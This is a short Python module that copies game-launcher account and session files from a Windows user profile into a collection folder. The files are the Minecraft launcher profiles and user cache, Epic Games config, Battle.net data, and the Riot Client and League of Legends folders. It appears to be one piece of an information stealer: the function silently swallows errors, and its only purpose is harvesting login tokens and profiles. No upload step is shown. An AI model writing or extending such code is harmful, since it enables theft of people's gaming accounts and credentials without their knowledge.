import os, shutil

def _safe_copytree(src, dst):
    try:
        shutil.copytree(src, dst, dirs_exist_ok=True)
    except Exception:
        pass

def collect(out_dir: str):
    gdir = os.path.join(out_dir, "games")
    os.makedirs(gdir, exist_ok=True)
    mc = os.path.expandvars(r"%APPDATA%\.minecraft")
    if os.path.isdir(mc):
        for fn in ("launcher_profiles.json", "usercache.json"):
            p = os.path.join(mc, fn)
            if os.path.isfile(p):
                try:
                    shutil.copy2(p, os.path.join(gdir, fn))
                except Exception:
                    pass
    epic = os.path.expandvars(r"%LOCALAPPDATA%\EpicGamesLauncher\Saved\Config\Windows")
    if os.path.isdir(epic):
        _safe_copytree(epic, os.path.join(gdir, "epic"))
    bnet = os.path.expandvars(r"%APPDATA%\Battle.net")
    if os.path.isdir(bnet):
        _safe_copytree(bnet, os.path.join(gdir, "battlenet"))
    riot = os.path.expandvars(r"%LOCALAPPDATA%\Riot Games")
    if os.path.isdir(riot):
        for fn in ("Riot Client", "League of Legends"):
            p = os.path.join(riot, fn)
            if os.path.isdir(p):
                _safe_copytree(p, os.path.join(gdir, fn))
